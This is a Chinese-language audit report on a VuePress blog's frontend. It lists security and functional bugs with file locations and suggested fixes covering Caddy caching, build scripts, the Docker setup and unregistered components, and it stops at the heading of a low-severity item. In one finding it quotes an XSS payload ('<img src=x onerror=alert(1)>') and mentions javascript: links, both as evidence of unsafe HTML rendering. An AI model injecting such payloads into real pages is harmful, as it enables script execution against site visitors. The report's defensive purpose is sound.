# work-blog-website-frontend 技术体检报告

这段时间站点的内容已经从几十篇涨到 `355` 篇 Markdown，`docs` 目录连图片带附件接近 `900MB`，但配置和组件基本还停在“个人试验田”的形态。我把前端从 `docs/.vuepress` 的入口、五个配置、十个组件，一路读到 `Dockerfile`、`Caddyfile`、`build.sh` 和 GitHub Actions，逐行对了一遍。

下面这份报告不是“最佳实践清单”，每条都带文件和行号，能直接开单排期。先给整体结论，再展模块。

## 0.结论先行

### 0.1.三句话总结

- 站点本身能跑，但“配置漂移”已经造成真实的安全与功能问题：三条加密规则全部指向不存在的目录，口令还写在同一个仓库里，等于给门上挂了把公开的锁。
- 真正拖住站点的是内容体积：单篇文章引用 `709` 张截图、`389MB`；`docs` 下 `2710` 个媒体文件共 `930MB`；`.git` 已经 `1.1GB`。
- 工程质量缺位：没有 `tsconfig`、没有 lint、没有测试，CI 只做 `install + build`；十个自定义组件里真正渲染出来的只有一两个，还有两个“假功能”在页面上。

### 0.2.问题总览（先看这 14 条）

| 编号   | 等级 | 状态   | 位置                                                         | 一句话                                                       |
| :----- | :--- | :----- | :----------------------------------------------------------- | :----------------------------------------------------------- |
| SEC-01 | 高   | 已确认 | [config.ts:35-41](work-blog-website-frontend/docs/.vuepress/config.ts#L35-L41) | 加密规则写的三个目录一个都不存在，受保护内容全部公开         |
| SEC-02 | 高   | 已确认 | [config.ts:37-39](work-blog-website-frontend/docs/.vuepress/config.ts#L37-L39) | 站点口令明文入库，并与 MySQL/ES/WP/Sentinel 示例口令复用 16 处 |
| BUG-01 | 高   | 已确认 | [client.ts:40-46](work-blog-website-frontend/docs/.vuepress/client.ts#L40-L46) | 智能助手、访问计数组件只 import 没注册，页面静默空白         |
| BUG-02 | 高   | 已确认 | [AIChatDrawer.vue:187-190](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L187-L190) | 生产 AI 走 `http://…:11434`，HTTPS 页面必被混合内容拦截      |
| BUG-03 | 高   | 已确认 | [Caddyfile:12-17](work-blog-website-frontend/Caddyfile#L12-L17) | HTML 也下发 7 天缓存，发布后旧页面引用已删除的 hash 资源     |
| BUG-07 | 高   | 已确认 | [002_2025_11_23_ljp_三维建模.md](work-blog-website-frontend/docs/9.立体建模/002_2025_11_23_ljp_三维建模.md) | 单页 709 张图、389MB，首屏与构建双爆                         |
| BUG-09 | 高   | 已确认 | [build.sh:17](build.sh#L17)                                  | 从仓库根执行会 `cd` 到仓库外；失败后仍继续推旧镜像           |
| SEC-03 | 高   | 潜在   | [AIChatDrawer.vue:38](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L38) | `marked` + `v-html` 无净化，接通即 XSS                       |
| SEC-04 | 高   | 已确认 | [AIChatDrawer.vue:189](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L189) | 公网 Ollama 无鉴权、无 TLS，GPU 可被白嫖                     |
| BUG-04 | 中   | 已确认 | [Caddyfile:9](work-blog-website-frontend/Caddyfile#L9)       | 任何不存在的 URL 都返回 200 + 首页，软 404                   |
| BUG-05 | 中   | 已确认 | [config.ts:93](work-blog-website-frontend/docs/.vuepress/config.ts#L93) | `docsDir` 少了 `work-blog-website-frontend/`，编辑链接全 404 |
| BUG-08 | 中   | 已确认 | `docs/.vuepress/public/mqtt.mp4`                             | 45MB 视频全仓库零引用，却随每次构建进入 dist                 |
| BUG-14 | 中   | 已确认 | [package.json](package.json#L1-L6)                           | `@iconify/json` 装在仓库根，CI 只在前端目录安装              |
| BUG-15 | 中   | 已确认 | [Dockerfile:1-6](work-blog-website-frontend/Dockerfile#L1-L6) | 镜像只搬本机 dist，没有构建阶段，换机器就跑不起来            |

### 0.3.体检数据快照

| 指标                    | 实测值               | 说明                                          |
| :---------------------- | :------------------- | :-------------------------------------------- |
| Markdown 篇数 / 体积    | `355` 篇 / `7.7MB`   | 内容量已经不小                                |
| `docs` 媒体文件         | `2710` 个 / `930MB`  | 图片、PDF、GIF、LUT 等                        |
| `docs/.vuepress/public` | `53MB`               | 其中 `mqtt.mp4` 占 `45MB`                     |
| 单篇最重文章            | `709` 张图 / `389MB` | `9.立体建模/002_…三维建模.md`                 |
| `.git` 目录             | `1.1GB`              | `gh-pages` 与主仓库各存一份，克隆/CI 检出都慢 |
| 自定义组件              | `10` 个              | 实际渲染的只有 `TestAntdUI`，其余多为死代码   |
| 自动化脚本              | `5` 个 npm script    | 无 lint、无 test、无 typecheck                |

## 1.项目概况与技术栈

### 1.1.模块划分

| 目录/文件                                                    | 作用                       | 本次结论                                        |
| :----------------------------------------------------------- | :------------------------- | :---------------------------------------------- |
| `docs/**/*.md`                                               | 站点内容，`355` 篇         | 内容规模是当前最大矛盾，图片未做任何压缩治理    |
| [docs/.vuepress/config.ts](work-blog-website-frontend/docs/.vuepress/config.ts) | 站点配置、加密、评论、搜索 | 加密路径失效、编辑链接错误、外链图标            |
| [docs/.vuepress/plume.config.ts](work-blog-website-frontend/docs/.vuepress/plume.config.ts) | 主题配置、导航、公告、页脚 | `logo` 用了相对路径，子页面大概率 404（待验证） |
| [docs/.vuepress/client.ts](work-blog-website-frontend/docs/.vuepress/client.ts) | 客户端组件注册、布局覆盖   | 组件注册不完整，是 BUG-01 的根因                |
| [docs/.vuepress/components](work-blog-website-frontend/docs/.vuepress/components) | 十个自定义组件             | 约 `1300` 行死代码，含两个假功能                |
| [docs/.vuepress/layout/CustomizationLayout.vue](work-blog-website-frontend/docs/.vuepress/layout/CustomizationLayout.vue) | 布局覆盖                   | 六个组件全部被注释，等于空壳                    |
| [Caddyfile](work-blog-website-frontend/Caddyfile)            | 生产静态服务               | 缺压缩、缓存策略错误、软 404、缺安全头          |
| [Dockerfile](work-blog-website-frontend/Dockerfile)          | 镜像封装                   | 只 `COPY dist`，无构建阶段，无 `.dockerignore`  |
| [build.sh](build.sh) / [container_build.sh](container_build.sh) | 本地打包发布               | 两个文件逐字节相同，路径写死且无 `set -e`       |
| [.github/workflows/deploy.yml](.github/workflows/deploy.yml) | GitHub Pages 部署          | 无缓存、无审计、无 PR 构建、无权限声明          |

### 1.2.构建与部署链路

现在是“一套源码、两条发布链路”，但两条链路的假设并不一致：

```text
链路 A（GitHub Pages）
main push
  → actions/checkout（fetch-depth: 0）
  → actions/setup-node@22
  → cd work-blog-website-frontend && npm install
  → DEPLOY_ENV=GITHUB_PAGES npm run docs:build   # base = /work-blog-website/
  → crazy-max/ghaction-github-pages@v4 → gh-pages 分支

链路 B（自有服务器）
build.sh（在 frontend 目录执行）
  → npm i
  → npm run docs:build                           # base = /
  → docker build -t limou3434/work-blog-website-frontend:1.0.0 .
      Dockerfile: COPY ./docs/.vuepress/dist ./dist
  → docker push
  → Caddy 监听 :3000，root /etc/caddy/dist
```

这里有三个值得注意的前提：

1. `docs:build` 每次都带 `--clean-cache --clean-temp`，把 [config.ts:52](work-blog-website-frontend/docs/.vuepress/config.ts#L52) 的 `cache: 'filesystem'` 完全抵消，构建永远是冷启动。
2. `Dockerfile` 不自建，`build.sh` 一旦构建失败（又没有 `set -e`），会把上一次的 `dist` 打进镜像推上去，发布“成功”但内容陈旧。
3. `base` 由 `DEPLOY_ENV` 切换，但组件里存在硬编码的 `/music.mp3`、`/artistic_1.jpg` 这类根路径，GitHub Pages 子路径部署会 404（当前组件未接线，属潜伏问题）。

### 1.3.依赖清单与用途

| 依赖                                                         | 版本                       | 实际用途                     | 判断                                                         |
| :----------------------------------------------------------- | :------------------------- | :--------------------------- | :----------------------------------------------------------- |
| `vuepress`                                                   | `2.0.0-rc.26`（精确锁定）  | 文档框架                     | 版本锁定是好事，但仍是 RC                                    |
| `vuepress-theme-plume`                                       | `1.0.0-rc.191`（精确锁定） | 主题                         | 同上                                                         |
| `@vuepress/bundler-vite`                                     | `2.0.0-rc.26`              | 构建                         | 与 vuepress 严格配套，正确                                   |
| `ant-design-vue`                                             | `^4.2.6`                   | 仅 `TestAntdUI` 演示组件使用 | 为演示把整套 UI 库放进主包，收益极低                         |
| `marked`                                                     | `16.4.2`（未声明）         | `AIChatDrawer` 渲染 Markdown | **幻影依赖**：来自 `mermaid` 的 `dev` 依赖，见 BUG-02 之外的依赖问题 |
| `mermaid`                                                    | `^11.12.1`                 | 主题 `mermaid: true`         | 合理，属 dev                                                 |
| `chart.js` / `echarts` / `markmap-*` / `artplayer` / `swiper` / `flowchart.ts` | 各自 `^`                   | 对应 `markdown` 扩展语法     | 合理，但只在对应页面按需加载才划算                           |
| `ogl` / `postprocessing`                                     | `^1.0.11` / `^6.38.0`      | 首页 `beams` 光效            | 首页专用，注意首屏体积                                       |
| `sass-embedded`                                              | `^1.86.3`                  | 主题样式编译                 | 合理                                                         |
| `http-server`                                                | `^14.1.1`                  | `docs:preview`               | 仅本地预览，可保留                                           |
| `@iconify/json`                                              | `^2.2.541`                 | 图标数据                     | **装错位置**：在仓库根，见 BUG-14                            |

> [!IMPORTANT]
> 补充：这个项目的 `dependencies` 与 `devDependencies` 的边界其实是“构建期依赖 vs 运行时依赖”，但静态站点所有依赖都只在构建期用。真正要紧的不是分区，而是**能不能在干净环境复现**，这一段现在的答案是“不能完全复现”。

### 1.4.本次没有覆盖的部分

这些不是我偷懒，是当前环境确实拿不到，结论里我不猜：

| 未覆盖项                                  | 原因                                                   |
| :---------------------------------------- | :----------------------------------------------------- |
| `npm ci` / `docs:build` 实际结果          | 仓库里没有 `node_modules`，本机也无法访问 npm registry |
| `npm audit` / CVE 清单                    | 同上，无法拉取审计数据                                 |
| 真实打包体积、antd 是否进主包             | 没有 `dist`，无法做 bundle 分析                        |
| 线上 HTTP 响应头、缓存命中、404 行为      | 无法访问部署环境，只能按 `Caddyfile` 推断              |
| Ollama 端点可达性、CORS、`OLLAMA_ORIGINS` | 外部服务，且 `11434` 是否公网开放需在服务器侧确认      |
| Giscus 实际加载、主题、评论权限           | 外部 GitHub App，无法在此验证                          |
| GitHub Pages 配额与 Actions 运行记录      | 无仓库权限                                             |
| 域名 TLS、反向代理、CDN                   | 基础设施不在仓库内                                     |
| 后端 `work-blog-website-backend`          | 本次范围是前端；脚本里的后端步骤全部被注释             |
| `.env`                                    | `env.sh` 指向根目录 `.env`，仓库中不存在               |
| 浏览器实测（点击、滚动、移动端）          | 只做静态阅读与配置核对，运行时行为单独标“待验证”       |

## 2.Bug 清单（按严重程度）

判级口径先说清楚：**高** = 线上可见故障、可被利用、或发布链会产出错误产物；**中** = 特定条件下故障或明显拖累体验/维护；**低** = 一致性、整洁度、潜在隐患。

### 2.1.高危

#### BUG-01｜智能助手和访问计数组件没有注册

- **位置**：[client.ts:18-22](work-blog-website-frontend/docs/.vuepress/client.ts#L18-L22)（import）、[client.ts:40-46](work-blog-website-frontend/docs/.vuepress/client.ts#L40-L46)（注册）、[blog/README.md:584](work-blog-website-frontend/docs/blog/README.md#L584) 与 [blog/README.md:586](work-blog-website-frontend/docs/blog/README.md#L586)（使用）
- **问题**：`AIChatDrawer` 只在第 22 行被 `import`，`enhance` 里没有对应的 `app.component('AIChatDrawer', …)`；`VisitorCounter` 连 import 都没有。VuePress 2 不会自动注册 `.vuepress/components` 下的组件（依赖里也没有 `@vuepress/plugin-register-components`），所以 Markdown 里的 `<AIChatDrawer />`、`<VisitorCounter />` 会走 `resolveComponent` 失败分支：控制台一条 warning，页面留空。
- **影响**：`/blog/` 页上“智能助手”入口和计数区域完全不渲染，属于静默失败；作者以为功能在线，读者以为站点没做完。
- **风险等级**：高
- **修复**：两条路，选一条，别拖着。

```ts
// 路线一：确实要保留，就补注册
import AIChatDrawer from './components/AIChatDrawer.vue'
import VisitorCounter from './components/VisitorCounter.vue'

enhance({ app }) {
  // ...
  app.component('AIChatDrawer', AIChatDrawer)
  app.component('VisitorCounter', VisitorCounter)
}
```

```md
<!-- 路线二：先下线，等接口和内容都就绪再上 -->
<!-- 已下线：见 issue #xxx，接口整改中 -->
```

> [!IMPORTANT]
> 补充：不要只补注册。`AIChatDrawer` 的请求地址还是 `http://`（BUG-02），注册上去等于把一个“点了必失败”的按钮放到线上。顺序应该是：先修接口，再注册；或者先下线。

#### BUG-02｜生产环境 AI 请求走 `http://…:11434`，HTTPS 页面必被拦截

- **位置**：[AIChatDrawer.vue:187-190](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L187-L190)（`getOllamaBaseUrl`）、[AIChatDrawer.vue:205](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L205)（`fetch`）
- **问题**：非本地环境返回 `http://edtechhub.com.cn:11434`。站点正式域名是 `https://wbw.edtechhub.com.cn`（[config.ts:89](work-blog-website-frontend/docs/.vuepress/config.ts#L89)），HTTPS 页面请求 HTTP 子资源属于 Mixed Content，Chrome/Edge/Firefox 默认直接拦截，请求根本发不出去。即便浏览器放行，Ollama 默认只允许 `localhost/127.0.0.1` 来源（`OLLAMA_ORIGINS`），跨域仍会被 CORS 挡。
- **影响**：生产环境这个功能实际不可用，报错信息还是 `Failed to fetch` 这种对用户无意义的文案；一旦有人配了 `OLLAMA_ORIGINS=*`，prompt 就明文过公网。
- **风险等级**：高
- **修复**：不要前端直连 Ollama，改成同源反代，鉴权和限流放在代理层。

```caddy
# Caddyfile
handle /api/ai/* {
    # 只有登录用户能过；静态站点没法藏密钥，建议接 Cloudflare Access 或 basicauth
    basicauth {
        limou $2a$14$替换成bcrypt哈希
    }
    reverse_proxy 127.0.0.1:11434
}
```

```ts
// AIChatDrawer.vue
const baseUrl = '/api/ai'   // 同源，无混合内容，无 CORS
```

同时把 `model: 'llama3:8b-instruct-q4_0'` 和超时时间抽成常量/配置，别散在函数里。

#### BUG-03｜Caddy 给 HTML 也下发 7 天缓存，部署后容易白屏

- **位置**：[Caddyfile:12-17](work-blog-website-frontend/Caddyfile#L12-L17)
- **问题**：`header /* { Cache-Control "public, max-age=604800" }` 的 matcher 是“所有路径”，HTML 也算在内；下面针对 `*.css`、`*.js`、`*.png` 的覆盖只对资源生效，HTML 反而拿到最长的缓存。Vite 产物的 JS/CSS 带 content hash，新部署后旧 hash 文件被删，而用户浏览器里还留着旧 HTML。
- **影响**：发布后最长 7 天内，部分用户会拿到“引用不存在 JS/CSS”的旧页面，表现为白屏、样式全丢；CDN 如果也缓存 HTML，影响面更大。这是典型的“发布成功、用户打不开”。
- **风险等级**：高
- **修复**：按资源类型分开，HTML 绝不长缓存，带 hash 的资源才 `immutable`：

```caddy
:3000 {
    root * /etc/caddy/dist
    encode zstd gzip

    header {
        X-Content-Type-Options nosniff
        Referrer-Policy strict-origin-when-cross-origin
    }

    # 带 hash 的构建产物，可以长缓存
    header /assets/* Cache-Control "public, max-age=31536000, immutable"
    # 页面入口，必须回源
    header /*.html Cache-Control "no-cache"
    header /*.css Cache-Control "public, max-age=604800"
    header /*.js Cache-Control "public, max-age=604800"
    header /*.png Cache-Control "public, max-age=2592000"

    try_files {path} {path}.html {path}/
    file_server

    handle_errors 404 {
        rewrite * /404.html
        file_server
    }
}
```

改完用 `curl -I` 验收：`/index.html` 应为 `no-cache`，`/assets/xxx.js` 应为 `immutable`，随便一个不存在的路径应是 `404`。

#### BUG-07｜单篇文章 709 张图、389MB

- **位置**：[002_2025_11_23_ljp_三维建模.md](work-blog-website-frontend/docs/9.立体建模/002_2025_11_23_ljp_三维建模.md)（`709` 处 `![...](`，正文 `150KB`）；资源目录 `docs/9.立体建模/assets`（`745` 个文件、`389MB`）；示例：[image-20251201021113828.png](work-blog-website-frontend/docs/9.立体建模/assets/image-20251201021113828.png) 约 `3.0MB`，[1764259094.gif](work-blog-website-frontend/docs/9.立体建模/assets/1764259094.gif) 约 `4.6MB`。
- **问题**：截图原图直出，单张 `2-3MB`，一页引用 `709` 张；没有压缩、没有限宽、没有转 WebP，只有主题默认的懒加载兜底。
- **影响**：读者滚动到哪就下载到哪，移动端流量和内存都吃不消；构建端要处理 700+ 资源，这正是 `--max-old-space-size=8192` 存在的原因；GitHub Pages 官方建议站点 ≤1GB、带宽 ≤100GB/月，这一篇文章就够把带宽吃掉一大截；CI 上传 `gh-pages` 也会变慢。
- **风险等级**：高
- **修复**：分三步，按成本从低到高。

```bash
# 1. 先做存量压缩（示例，sharp-cli）
npx sharp-cli -i "docs/9.立体建模/assets/*.png" -o compressed --width 1600 --format webp --quality 80
```

```md
<!-- 2. 展示尺寸交给 Markdown，主题已开启 image.size（config.ts:124-129） -->
![截图](./assets/image-20251201021113828.png =800x)
```

3. 长期把“截图先压到 1600px 宽、统一 WebP”写进贡献规范；超过 50MB 的素材（LUT、视频、工程文件）放对象存储，仓库里只留链接。注意 `markdownPower.imageSize` 已经在 [config.ts:158-160](work-blog-website-frontend/docs/.vuepress/config.ts#L158-L160) 打开，但只对写了尺寸的图片生效，现状是一张都没写。

#### BUG-09｜构建脚本路径写死，失败后还会继续推镜像

- **位置**：[build.sh:17](build.sh#L17)、[build.sh:20-21](build.sh#L20-L21)；[container_build.sh](container_build.sh) 与 [build.sh](build.sh) 两个文件 `738` 字节完全相同。
- **问题**：脚本假设自己在某个目录下执行，`cd ../work-blog-website-frontend/` 从仓库根执行会跳到仓库外；没有 `set -e`，`npm run docs:build` 失败后仍会 `docker build` + `docker push`，把旧的 `docs/.vuepress/dist` 推上去。两个脚本内容一模一样，改一处必然漏另一处。
- **影响**：新人按 README 在根目录执行直接报错；老手在本地构建失败时，线上被“成功”推了一份旧内容，排查成本极高。
- **风险等级**：高
- **修复**：

```bash
#!/usr/bin/env bash
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
FRONTEND="$ROOT/work-blog-website-frontend"

cd "$FRONTEND"
npm ci
npm run docs:build

test -f docs/.vuepress/dist/index.html || {
  echo "[erro] dist 不存在，构建没有成功，终止发布" >&2
  exit 1
}

docker build -t limou3434/work-blog-website-frontend:1.0.0 .
docker push limou3434/work-blog-website-frontend:1.0.0
```

`container_build.sh` 直接删掉或改成 `exec ./build.sh`，不要维护两份。

### 2.2.中危

#### BUG-04｜软 404：任何不存在的 URL 都返回 200 + 首页

- **位置**：[Caddyfile:9](work-blog-website-frontend/Caddyfile#L9)
- **问题**：`try_files {path} {path}/ /index.html` 的兜底是 `index.html`，文件存在就返回 `200`，主题自带的 `404.html` 永远用不上。
- **影响**：搜索引擎会把大量垃圾 URL 当正常页收录；监控和访问日志失真；站内死链永远不会暴露；用户输错地址看到的是首页，不是“找不到”。
- **风险等级**：中
- **修复**：兜底交给 `file_server` 的 404，再用 `handle_errors` 渲染 404 页（见 BUG-03 的 Caddyfile 片段）。验收命令：

```bash
curl -s -o /dev/null -w "%{http_code}\n" https://wbw.edtechhub.com.cn/not-exist-page
# 期望 404，不是 200
```

#### BUG-05｜“编辑此页”链接全部 404

- **位置**：[config.ts:92-94](work-blog-website-frontend/docs/.vuepress/config.ts#L92-L94)
- **问题**：`docsDir: 'docs'`，但仓库里实际路径是 `work-blog-website-frontend/docs`。主题拼出来的编辑地址是 `https://github.com/limou3434/work-blog-website/blob/main/docs/...`，少了一层目录。
- **影响**：每篇文章右下角“编辑此页”都跳到 GitHub 404；README 里鼓励贡献者走 PR 流程，这个入口正好是他们的第一步。
- **风险等级**：中
- **修复**：

```ts
docsRepo: 'https://github.com/limou3434/work-blog-website',
docsDir: 'work-blog-website-frontend/docs',
docsBranch: 'main',
```

顺带验证 `changelog` 和 `contributors` 是否也依赖 `docsDir`。

#### BUG-06｜友链导航链接与页面 permalink 不一致

- **位置**：[navbar.ts:16](work-blog-website-frontend/docs/.vuepress/navbar.ts#L16) 指向 `/FRIENDS.md`；[FRIENDS.md:5](work-blog-website-frontend/docs/FRIENDS.md#L5) 的 permalink 是 `/friends/`；[collections.ts:15](work-blog-website-frontend/docs/.vuepress/collections.ts#L15) 又用同一个字符串做集合黑名单。
- **问题**：导航配置里的 `.md` 路径不是最终路由。VuePress 生成的页面路径是 `/friends/`（`FRIENDS.html` 也不是），导航却把原始源文件名写进去了。
- **影响**：点“友链”大概率 404 或落到未注册路由；黑名单和导航各写一份，改名时必漏一处。
- **风险等级**：中
- **状态**：配置不一致已确认，具体点击表现待构建后验证（见 P-02）。
- **修复**：统一用 permalink `/friends/`；把“导航排除项”抽成一个常量，navbar 和 collections 都引用它。

#### BUG-08｜45MB 视频等一批资源零引用却进 dist

- **位置**：[docs/.vuepress/public/mqtt.mp4](work-blog-website-frontend/docs/.vuepress/public/mqtt.mp4)（`45,308,577` 字节，全仓库无引用）；`music.mp3` / `music.jpg` 只被未接线的 [MusicPlayer.vue:100-101](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L100-L101) 引用；`artistic_1..4.jpg` 只被未接线的 [BentoGallery.vue:6-9](work-blog-website-frontend/docs/.vuepress/components/BentoGallery.vue#L6-L9) 引用；`background.jpg`、`assets/pexels_startup_stock_photos.jpg` 无引用。
- **问题**：`public` 目录是原样拷贝，不管有没有人用。
- **影响**：每次构建、每次部署、每次 Docker 上下文都多背 `50MB+`；GitHub Pages 带宽和仓库体积白白被占。
- **风险等级**：中
- **修复**：删除 `mqtt.mp4`（或移到对象存储并在文章里放外链）；保留 `text.pdf`、`code.jpg`、`assets/pexels_goumbik.jpg`（[blog/README.md:6](work-blog-website-frontend/docs/blog/README.md#L6) 的封面）。删前跑一遍全仓库引用检查：

```bash
grep -rn "mqtt.mp4" docs || echo "确认无引用"
```

#### BUG-10｜双站点部署下的硬编码绝对路径（潜伏）

- **位置**：[MusicPlayer.vue:100-101](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L100-L101)（`/music.mp3`、`/music.jpg`）；[BentoGallery.vue:6-9](work-blog-website-frontend/docs/.vuepress/components/BentoGallery.vue#L6-L9)（`/artistic_*.jpg`）；`base` 切换逻辑在 [config.ts:11](work-blog-website-frontend/docs/.vuepress/config.ts#L11)、[config.ts:15](work-blog-website-frontend/docs/.vuepress/config.ts#L15)。
- **问题**：GitHub Pages 部署时 `base = /work-blog-website/`，这些 `/xxx` 根路径不会自动加前缀。
- **影响**：当前组件未接线，所以是潜伏问题；哪天按 BUG-01 的方式重新挂上，GitHub Pages 站点立刻图裂/音频 404。
- **风险等级**：中
- **修复**：静态资源交给 Markdown/Vite 处理；组件内确实要写路径时用 `withBase()`：

```ts
import { withBase } from 'vuepress/client'
const cover = withBase('/music.jpg')
```

#### BUG-11｜智能助手每次输入都重解析全部历史消息

- **位置**：[AIChatDrawer.vue:38](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L38)、[AIChatDrawer.vue:48](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L48)、[AIChatDrawer.vue:162](work-blog-website-frontend/docs/.vuepress/components/AIChatDrawer.vue#L162)
- **问题**：模板里直接调用 `renderMarkdown(item.content)`，而 `inputVal` 是 `v-model`，每敲一个字都触发组件重渲染，所有历史消息的 Markdown 全部重新 parse 一次。
- **影响**：对话一长，输入框明显掉帧；移动端更明显。
- **风险等级**：中
- **修复**：渲染结果缓存到消息对象里，只在内容变化时算一次：

```ts
const rendered = computed(() =>
  chatList.value.map(m => (m.loading ? '' : renderMarkdown(m.content)))
)
```

模板改成 `v-html="rendered[idx]"`，`v-model` 更新就不会再触发重新解析。

#### BUG-12｜MdContribute 的预览实现既不准也不安全

- **位置**：[MdContribute.vue:106-117](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L106-L117)（手写替换）、[MdContribute.vue:35](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L35)（`v-html`）、[MdContribute.vue:59](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L59)（`window`）、[MdContribute.vue:74-98](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L74-L98)（读文件）、[MdContribute.vue:119-125](work-blog-website-frontend/docs/.vuepress/components/MdContribute.vue#L119-L125)（假提交）。
- **问题**：
  1. 第 110 行先把 `\n` 换成 `<br>`，第 111 行再用 `/^#{1,6} /gm` 匹配标题。换行都没了，`^` 永远匹配不到行首，**标题语法实际是死代码**。
  2. 代码块内容不转义，`<img src=x onerror=alert(1)>` 会作为 HTML 执行；链接替换直接把 `$2` 写进 `href`，`javascript:` 协议也放行。
  3. `const windowWidth = ref(window.innerWidth)` 在 `setup` 顶层，这个组件一旦被 SSR 渲染就会 `ReferenceError`。
  4. 读文件没有大小上限，选一个 200MB 的 `.md` 直接卡死页面。
  5. “提交成功（仅本地模拟）”是假提交。
- **影响**：预览结果不可信；XSS；SSR 潜在构建失败；用户以为内容真的提交了。
- **风险等级**：中
- **修复**：不要手写 Markdown 解析。用 `markdown-it` + `DOMPurify`，或者干脆删掉这个组件（它现在也没接线）。如果保留：

```vue
<script setup>
import MarkdownIt from 'markdown-it'
import DOMPurify from 'dompurify'
import { ref, computed, onMounted } from 'vue'

const md = new MarkdownIt({ html: false, linkify: true })
const mdContent = ref('')
const renderedMd = computed(() => DOMPurify.sanitize(md.render(mdContent.value)))

const windowWidth = ref(0)
onMounted(() => { windowWidth.value = window.innerWidth })
</script>
```

读文件前加 `if (file.size > 2 * 1024 * 1024) { alert('文件超过 2MB'); return }`，提交按钮要么接真实接口，要么删掉。

#### BUG-13｜MusicPlayer 的失败路径会递归，音量调节会泄漏节点

- **位置**：[MusicPlayer.vue:202-211](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L202-L211)（重复初始化）、[MusicPlayer.vue:232-240](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L232-L240)（递归重试）、[MusicPlayer.vue:271-282](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L271-L282)（每次 input 新建 GainNode）、[MusicPlayer.vue:260-268](work-blog-website-frontend/docs/.vuepress/components/MusicPlayer.vue#L260-L268)（进度点击用 `e.target`）。
- **问题**：
  1. 同一个 `<audio>` 只能调用一次 `createMediaElementSource`，第 210 行在 context 关闭后再次 `initVisualizer()` 会抛 `InvalidStateError`，然后进 catch，第 238 行又递归 `togglePlay()`，没有任何次数上限。
  2. `setVolume` 在每次 `input` 事件里 `createGain()`，旧的 gain 节点不 `disconnect`，滑一次音量就多一个节点。
  3. 进度条点击取的是 `e.target` 的 rect。用户点到 `.progress-current` 子元素时，rect 宽度是进度宽度而不是整条宽度，算出来的百分比偏大，跳转位置不对。
- **影响**：播放失败时弹窗刷屏、递归调用；长时间调音量内存上涨；进度条“点哪跳哪”不准。
- **风险等级**：中（组件当前未接线，属潜伏）
- **修复**：抓重点改三处：

```ts
let source: MediaElementAudioSourceNode | null = null
let gainNode: GainNode | null = null

const initVisualizer = () => {
  if (!audioRef.value || source) return   // 只初始化一次
  // ...
  source = audioContext.createMediaElementSource(audioRef.value)
  gainNode = audioContext.createGain()
  source.connect(analyser!)
  analyser!.connect(gainNode)
  gainNode.connect(audioContext.destination)
}

const setVolume = () => {
  if (!audioRef.value) return
  audioRef.value.volume = volume.value
  if (gainNode) gainNode.gain.value = volume.value   // 复用，不新建
}

const setProgress = (e: MouseEvent) => {
  const bar = e.currentTarget as HTMLElement   // 用 currentTarget，不用 target
  const rect = bar.getBoundingClientRect()
  // ...
}
```

递归重试加个 `retry < 1` 的守卫，或者直接去掉“再调一次自己”的逻辑。

#### BUG-14｜`@iconify/json` 装在仓库根，CI 不会安装

- **位置**：[package.json](package.json#L1-L6)（根目录，只有 `@iconify/json`，没有 `name`、没有 `private`、没有 `scripts`）；[work-blog-website-frontend/package.json](work-blog-website-frontend/package.json)；[deploy.yml:31-33](.github/workflows/deploy.yml#L31-L33) 只 `cd work-blog-website-frontend && npm install`。
- **问题**：图标数据包在根 `node_modules`，前端目录的解析会向上找到它，所以本机“碰巧能跑”；CI 只在前端目录安装，根依赖不会被装。
- **影响**：构建结果依赖“谁在本机装过”，不可复现；如果主题在构建期需要 iconify 数据，CI 会失败或图标缺失。
- **风险等级**：中
- **状态**：位置错误已确认，是否导致 CI 失败待验证（见 P-04）。
- **修复**：把 `@iconify/json` 移到前端 `devDependencies`；根 `package.json` 要么删掉，要么改成明确的 workspace：

```json
{
  "name": "work-blog-website",
  "private": true,
  "workspaces": ["work-blog-website-frontend"]
}
```

#### BUG-15｜Dockerfile 只搬产物，没有构建阶段

- **位置**：[Dockerfile:1-6](work-blog-website-frontend/Dockerfile#L1-L6)；前端目录无 `.dockerignore`。
- **问题**：`COPY ./docs/.vuepress/dist ./dist` 要求宿主机先构建好；注释写的是 `npm run build`，实际脚本叫 `docs:build`；构建上下文是整个 `work-blog-website-frontend`（含 `894MB` 的 docs 资源、`217MB` 的 `temp/`）。
- **影响**：换机器/换 CI 无法直接 `docker build`；上下文传输慢；镜像不可复现；注释误导后来者。
- **风险等级**：中
- **修复**：多阶段构建 + `.dockerignore`：

```dockerfile
FROM node:22-alpine AS build
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY docs ./docs
RUN npm run docs:build

FROM caddy:2.10.0
COPY Caddyfile /etc/caddy/Caddyfile
COPY --from=build /app/docs/.vuepress/dist /etc/caddy/dist
EXPOSE 3000
```

```text
# .dockerignore
node_modules
docs/.vuepress/.cache
docs/.vuepress/.temp
docs/.vuepress/dist
temp
copy
.git
```

#### BUG-18｜访问计数是假的

- **位置**：[VisitorCounter.vue:14-17](work-blog-website-frontend/docs/.vuepress/components/VisitorCounter.vue#L14-L17)
- **问题**：`onMounted` 里直接 `visitorCount.value = 1`，没有任何请求。
- **影响**：页面上永远显示“本次访问计数：1”，看起来像真实统计，实际是装饰；再叠加 BUG-01，连这个 1 都看不到。
- **风险等级**：中
- **修复**：接真实计数（如 Umami/Plausible 的公开 API，或自建接口），或者删掉。不要保留假数据，这类“看起来能用”的假功能最消耗信任。

### 2.3.低危

#### BUG-16｜所有学习集合的标题都叫“学习集合”

